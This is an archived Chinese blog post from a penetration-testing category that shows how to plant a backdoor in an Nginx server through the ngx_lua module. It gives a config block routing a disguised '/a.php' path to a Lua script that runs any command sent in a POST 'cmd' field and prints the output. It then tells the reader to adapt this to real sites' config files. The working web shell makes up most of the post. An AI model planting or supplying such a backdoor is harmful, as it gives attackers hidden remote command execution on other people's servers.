---
title: Nginx Lua Backdoor | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/nginx-lua-backdoor
published_at: '2019-09-01'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- backdoor
summary: 安装有ngxlua模块，在openresty和tengine中是默认安装了ngxlua模块的。
license: 版权归原作者所有
content_hash: sha256:0d38f384ac3bbe6c83c435186e5ff524650811b1f9d6407a717cd3f8551e4f0b
---

> **原文标题**：Nginx Lua Backdoor | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/nginx-lua-backdoor>
> **发布日期**：2019-09-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Nginx Lua Backdoor

安装有ngxlua模块，在openresty和tengine中是默认安装了ngxlua模块的。

Y4er2019年9月1日1 分钟阅读

[#backdoor](/tags/backdoor/)

文章目录

[要求](#要求)[步骤](#步骤)[文后](#文后)

在先知看到了apache利用lua留后门，就想着用nginx也试试

## 要求

安装有ngx_lua模块，在openresty和tengine中是默认安装了ngx_lua模块的。

我这里拿openresty举例，你可以在这里[下载win平台](https://openresty.org/download/openresty-1.15.8.1-win64.zip)打包好的。

## 步骤

找到conf/nginx.conf，在server块中添加路由

```nginx
location = /a.php {
    default_type 'text/plain';
    content_by_lua_file lua/backdoor.lua;
}
```

然后创建`lua/backdoor.lua`脚本，你也可以创建在任意位置，不过要对应上文的`content_by_lua_file`字段

```lua
ngx.req.read_body()
local post_args = ngx.req.get_post_args()
local cmd = post_args["cmd"]
if cmd then
    f_ret = io.popen(cmd)
    local ret = f_ret:read("*a")
    ngx.say(string.format("%s", ret))
end
```

重载nginx

```bash
nginx -s reload
```

浏览器访问

![20190901174819](./images/01.webp)

## 文后

在实际的环境中，conf文件并不固定，你需要针对不同站点的配置文件去修改。

而location你可以更灵活一些，毕竟他能用正则表达式🙄，具体怎么用看你自己咯。

参考链接

1. <https://github.com/netxfly/nginx_lua_security>
2. <https://xz.aliyun.com/t/6088>

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**广东强网杯两道Web Writeup**](/posts/guangdong-qwbctf-writeup/)

[下一篇 →**Encrypt Reverse Shell**](/posts/encrypt-reverse-shell/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2021年3月26日5 分钟阅读

## [使用C#开发IIS模块后门](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

iis后门的两种形式 根据微软的文档，iis开发功能分为两种，分别是IIS module和IIS handler，即IIS模块和IIS处理程序。

[#开发](/tags/%E5%BC%80%E5%8F%91/)[#后门](/tags/%E5%90%8E%E9%97%A8/)[#.NET](/tags/.NET/)[#backdoor](/tags/backdoor/)

[→](/posts/using-csharp-to-develop-the-iis-module-backdoor/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2023年9月1日1 分钟阅读

## [devtunnel 微软的隧道工具](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

当我本地有个python起的web服务时，可以通过devtunnel转发出去。

[#devtunnel](/tags/devtunnel/)[#隧道](/tags/%E9%9A%A7%E9%81%93/)[#工具](/tags/%E5%B7%A5%E5%85%B7/)

[→](/posts/devtunnel-the-tunneling-tool-of-microsoft/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年9月30日2 分钟阅读

## [梦游一次从jmx到rce](/posts/from-jmx-to-rce/)

service:jmx:rmi:///jndi/rmi://1.1.1.157:9003/jmxrmi jconsole连上去之后发现一些敏感的账号密码。

[#jmx](/tags/jmx/)[#RCE](/tags/RCE/)[#pentest](/tags/pentest/)

[→](/posts/from-jmx-to-rce/)
